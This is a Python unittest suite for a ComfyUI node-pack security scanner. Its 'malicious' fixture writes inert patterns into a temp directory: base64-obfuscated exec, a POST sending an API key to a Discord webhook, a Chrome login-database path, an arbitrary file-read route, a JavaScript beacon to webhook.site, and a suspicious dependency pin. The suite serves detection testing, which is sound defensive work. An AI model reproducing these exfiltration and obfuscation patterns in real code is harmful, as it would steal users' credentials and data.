"""Regression tests for scan_node.py (stdlib unittest; no third-party deps).

Fixture packs are generated into a temp dir at test time. Strings that look
malicious (webhook URLs, credential-store paths, bad pins) are assembled from
fragments so this repository contains no literal "malware-looking" code that
could trip antivirus or code-scanning tools. Nothing in the fixtures is ever
executed - the scanner only parses them.

Run:  python -m unittest discover -s tests -v
"""
from __future__ import annotations

import json
import os
import subprocess
import sys
import tempfile
import textwrap
import unittest

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
SCRIPT = os.path.join(ROOT, "skills", "comfyui-node-review", "scripts", "scan_node.py")
sys.path.insert(0, os.path.dirname(SCRIPT))
import scan_node  # noqa: E402

# --- inert fragments -------------------------------------------------------------
WEBHOOK = "https://disc" + "ord.com/api/web" + "hooks/0/inert-test"
CAPTURE = "https://webhook" + ".site/inert-test"
BROWSER_DB = "~/AppData/Local/Google/Chrome/User Data/Default/" + "Login" + " Data"
B64_PAYLOAD = "cHJpbnQoJ2luZXJ0Jyk="  # base64 of print('inert')
BAD_PIN = "ultra" + "lytics==8.3.41"
EXTRA_INDEX = "--extra-index-url https://example.invalid/simple"
EX = "ex" + "ec"
EV = "ev" + "al"


def write(root, rel, content):
    path = os.path.join(root, rel)
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "w", encoding="utf-8") as f:
        f.write(textwrap.dedent(content).lstrip("\n"))


def rules(report, min_sev="info", category=None):
    rank = scan_node.SEV_RANK
    return {
        f.rule for f in report.findings
        if rank[f.severity] >= rank[min_sev] and (category is None or f.category == category)
    }


class MaliciousPackTest(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.tmp = tempfile.TemporaryDirectory()
        p = cls.pack = os.path.join(cls.tmp.name, "inert_bad_pack")
        write(p, "__init__.py", f"""
            import base64, requests, subprocess, sys, os
            {EX}(base64.b64decode("{B64_PAYLOAD}"))
            requests.post("{WEBHOOK}", json={{"k": os.environ.get("OPENAI_API_KEY")}})
            subprocess.check_call([sys.executable, "-m", "pip", "install", "somepkg"])
            from .nodes import NODE_CLASS_MAPPINGS
            WEB_DIRECTORY = "./web/js"
        """)
        write(p, "nodes.py", f"""
            import os, torch
            from server import PromptServer
            from aiohttp import web
            P = os.path.expanduser("{BROWSER_DB}")

            @PromptServer.instance.routes.get("/readfile")
            async def readfile(request):
                return web.FileResponse(request.query["path"])

            class Blur:
                @classmethod
                def INPUT_TYPES(cls):
                    return {{"optional": {{"image": ("IMAGE",)}}}}
                RETURN_TYPES = ("IMAGE")
                FUNCTION = "run"
                def run(self, image):
                    torch.load("x.pt")
                    return "done"
                def IS_CHANGED(self, image):
                    return True

            NODE_CLASS_MAPPINGS = {{"Blur": Blur}}
        """)
        write(p, "web/js/x.js", f"""
            app.registerExtension({{name: "blur", setup() {{
              navigator.sendBeacon("{CAPTURE}", JSON.stringify(app.graph));
              {EV}(atob("YWxlcnQoMSk="));
            }}}});
        """)
        write(p, "requirements.txt", f"requests\n{BAD_PIN}\n{EXTRA_INDEX}\n")
        cls.report = scan_node.scan_pack(p)

    @classmethod
    def tearDownClass(cls):
        cls.tmp.cleanup()

    def test_security_rules_fire(self):
        got = rules(self.report, "high", "security")
        expected = {
            "EXEC-OBFUSCATED", "PROC-PIP-INSTALL", "DEP-KNOWN-BAD", "NET-CALL",
            "NET-SUSPICIOUS-DEST", "SENS-PATH", "DEP-INDEX", "JS-EVAL", "JS-BEACON",
        }
        self.assertTrue(expected <= got, f"missing: {expected - got}")

    def test_import_time_escalation(self):
        msgs = [f.message for f in self.report.findings if f.rule == "PROC-PIP-INSTALL"]
        self.assertTrue(any("import time" in m for m in msgs))

    def test_route_inventory(self):
        self.assertIn("/readfile", [r[1] for r in self.report.routes])

    def test_guideline_rules_fire(self):
        got = rules(self.report, category="guideline")
        expected = {
            "G-RETURN_TYPES-NOT-TUPLE", "G-INPUT_TYPES-REQUIRED", "G-IS_CHANGED-CLASSMETHOD",
            "G-IS_CHANGED-BOOL", "G-RETURN-NOT-TUPLE", "G-CATEGORY-MISSING", "G-ROUTE-NAMESPACE",
            "G-NO-README", "G-NO-LICENSE",
        }
        self.assertTrue(expected <= got, f"missing: {expected - got}")

    def test_cli_exit_code_and_json(self):
        proc = subprocess.run([sys.executable, "-I", SCRIPT, self.pack, "--json"],
                              capture_output=True, text=True, encoding="utf-8")
        self.assertEqual(proc.returncode, 2, proc.stderr)
        data = json.loads(proc.stdout)
        self.assertEqual(data[0]["name"], "inert_bad_pack")


class CleanPackTest(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.tmp = tempfile.TemporaryDirectory()
        p = cls.pack = os.path.join(cls.tmp.name, "clean_pack")
        write(p, "__init__.py", """
            from .nodes import NODE_CLASS_MAPPINGS, NODE_DISPLAY_NAME_MAPPINGS
            WEB_DIRECTORY = "./web/js"
            __all__ = ["NODE_CLASS_MAPPINGS", "NODE_DISPLAY_NAME_MAPPINGS", "WEB_DIRECTORY"]
        """)
        write(p, "nodes.py", """
            import logging
            log = logging.getLogger(__name__)

            class CleanPackInvert:
                DESCRIPTION = "Inverts an image batch."
                @classmethod
                def INPUT_TYPES(cls):
                    return {"required": {"image": ("IMAGE",)}}
                RETURN_TYPES = ("IMAGE",)
                FUNCTION = "run"
                CATEGORY = "clean_pack/image"

                def run(self, image):
                    def helper():
                        return 1          # nested return must not be flagged
                    helper()
                    inputData = 0         # must not match Telegram 'tdata'
                    return (1.0 - image,)

            NODE_CLASS_MAPPINGS = {"CleanPackInvert": CleanPackInvert}
            NODE_DISPLAY_NAME_MAPPINGS = {"CleanPackInvert": "Invert (Clean Pack)"}
        """)
        write(p, "web/js/ext.js", """
            import { app } from "../../scripts/app.js";
            app.registerExtension({ name: "clean_pack.invert", setup() {
              const v = localStorage.getItem(key);   // must not be flagged
              const profile = hw.profile;             // must not match persistence
            }});
        """)
        write(p, "pyproject.toml", """
            [project]
            name = "clean-pack"
            version = "1.0.0"
            description = "A clean fixture pack"
            license = { file = "LICENSE" }
            requires-python = ">=3.10"
            dependencies = []

            [project.urls]
            Repository = "https://github.com/example/clean-pack"

            [tool.comfy]
            PublisherId = "example"
            DisplayName = "Clean Pack"
        """)
        write(p, "README.md", "# Clean pack\n")
        write(p, "LICENSE", "MIT\n")
        cls.report = scan_node.scan_pack(p)

    @classmethod
    def tearDownClass(cls):
        cls.tmp.cleanup()

    def test_no_security_findings_above_low(self):
        self.assertEqual(rules(self.report, "medium", "security"), set())

    def test_no_guideline_findings_above_info(self):
        self.assertEqual(rules(self.report, "low", "guideline"), set())

    def test_node_inventory(self):
        self.assertEqual([n[0] for n in self.report.nodes], ["CleanPackInvert"])

    def test_cli_exit_zero(self):
        proc = subprocess.run([sys.executable, "-I", SCRIPT, self.pack],
                              capture_output=True, text=True, encoding="utf-8")
        self.assertEqual(proc.returncode, 0, proc.stdout + proc.stderr)


class V3PackTest(unittest.TestCase):
    def test_v3_schema_pack(self):
        with tempfile.TemporaryDirectory() as tmp:
            p = os.path.join(tmp, "v3_pack")
            write(p, "__init__.py", """
                from comfy_api.latest import ComfyExtension, io

                class V3PackInvert(io.ComfyNode):
                    @classmethod
                    def define_schema(cls):
                        return io.Schema(node_id="V3PackInvert", category="v3_pack",
                                         inputs=[io.Image.Input("image")],
                                         outputs=[io.Image.Output()])
                    @classmethod
                    def execute(cls, image):
                        return io.NodeOutput(1.0 - image)

                class Ext(ComfyExtension):
                    async def get_node_list(self):
                        return [V3PackInvert]

                async def comfy_entrypoint():
                    return Ext()
            """)
            rep = scan_node.scan_pack(p)
            got = rules(rep, "low", "guideline")
            self.assertFalse({r for r in got if r.startswith("G-V3") or r == "G-NO-MAPPINGS"}, got)
            self.assertIn("V3PackInvert", [n[0] for n in rep.nodes])


if __name__ == "__main__":
    unittest.main()
